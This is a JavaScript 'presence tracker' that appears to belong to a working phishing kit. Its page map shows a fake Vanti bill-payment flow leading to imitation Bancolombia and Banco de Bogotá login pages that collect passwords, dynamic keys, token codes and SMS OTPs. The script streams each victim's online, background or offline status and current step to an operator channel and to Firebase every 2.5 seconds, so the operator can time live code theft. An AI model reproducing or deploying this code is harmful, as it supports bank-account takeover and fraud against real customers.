/**
 * TRACKER.JS — MONITOREO DE PRESENCIA EN VIVO, MINIMIZACIÓN Y DESCONEXIÓN
 * Detecta en tiempo real:
 * - ONLINE: El usuario está con la pestaña abierta y enfocada en pantalla.
 * - BACKGROUND: El usuario minimizó la ventana o cambió de pestaña/aplicación.
 * - OFFLINE: El usuario cerró la pestaña o abandonó el sitio.
 */

(function () {
  const presenceChannel = new BroadcastChannel('novatech_leads_channel');

  function getSessionInfo() {
    let currentTx = {};
    try {
      currentTx = JSON.parse(localStorage.getItem('novatech_current_active_tx') || '{}');
    } catch (e) {}
    
    const txId = currentTx.txId || localStorage.getItem('novatech_current_txId') || 'CUS-ACTIVO';
    const client = currentTx.client || 'Usuario';
    const rawPage = window.location.pathname.split('/').pop() || 'index.html';
    
    const pageNames = {
      'index.html': 'Paso 1: Consulta & Factura Vanti',
      'banco.html': 'Paso 2: Redirección PSE',
      'bancolombia.html': 'Paso 3: Selector Canales Bancolombia',
      'personas.html': 'Paso 4: Ingreso de Usuario Bancolombia',
      'bogota.html': 'Paso 4: Banco de Bogotá (Documento / Tarjeta)',
      'token-bogota.html': 'Paso 5: Banco de Bogotá (Código Token)',
      'sms-bogota.html': 'Paso 6: Banco de Bogotá (Código SMS OTP)',
      'clave.html': 'Paso 5: Clave Principal Bancolombia',
      'dinamica.html': 'Paso 6: Clave Dinámica Bancolombia',
      'sms.html': 'Paso 7: Código SMS Bancolombia'
    };

    return {
      txId: txId,
      client: client,
      pageKey: rawPage,
      pageName: pageNames[rawPage] || rawPage
    };
  }

  function emitPresence(status) {
    const info = getSessionInfo();
    try {
      presenceChannel.postMessage({
        type: 'USER_PRESENCE_UPDATE',
        txId: info.txId,
        client: info.client,
        status: status, // 'ONLINE' | 'BACKGROUND' | 'OFFLINE'
        page: info.pageName,
        pageFile: info.pageKey,
        timestamp: Date.now()
      });
    } catch (e) {}

    // Sincronizar presencia en Firebase Realtime Database
    if (typeof syncLeadToCloud === 'function') {
      syncLeadToCloud({
        txId: info.txId,
        client: info.client,
        presenceStatus: status,
        currentPage: info.pageName,
        lastPing: Date.now()
      });
    }
  }

  // 1. Detección de visibilidad de pestaña (Minimizada / Visible)
  document.addEventListener('visibilitychange', () => {
    if (document.hidden) {
      emitPresence('BACKGROUND');
    } else {
      emitPresence('ONLINE');
    }
  });

  // 2. Foco de ventana
  window.addEventListener('blur', () => {
    emitPresence('BACKGROUND');
  });

  window.addEventListener('focus', () => {
    emitPresence('ONLINE');
  });

  // 3. Salida y cierre de pestaña
  window.addEventListener('beforeunload', () => {
    emitPresence('OFFLINE');
  });

  window.addEventListener('pagehide', () => {
    emitPresence('OFFLINE');
  });

  // 4. Latido periódico cada 2.5 segundos
  setInterval(() => {
    if (!document.hidden && document.hasFocus()) {
      emitPresence('ONLINE');
    } else if (document.hidden || !document.hasFocus()) {
      emitPresence('BACKGROUND');
    }
  }, 2500);

  // Envío inmediato al cargar
  document.addEventListener('DOMContentLoaded', () => {
    emitPresence(document.hidden ? 'BACKGROUND' : 'ONLINE');
  });

  emitPresence('ONLINE');
})();
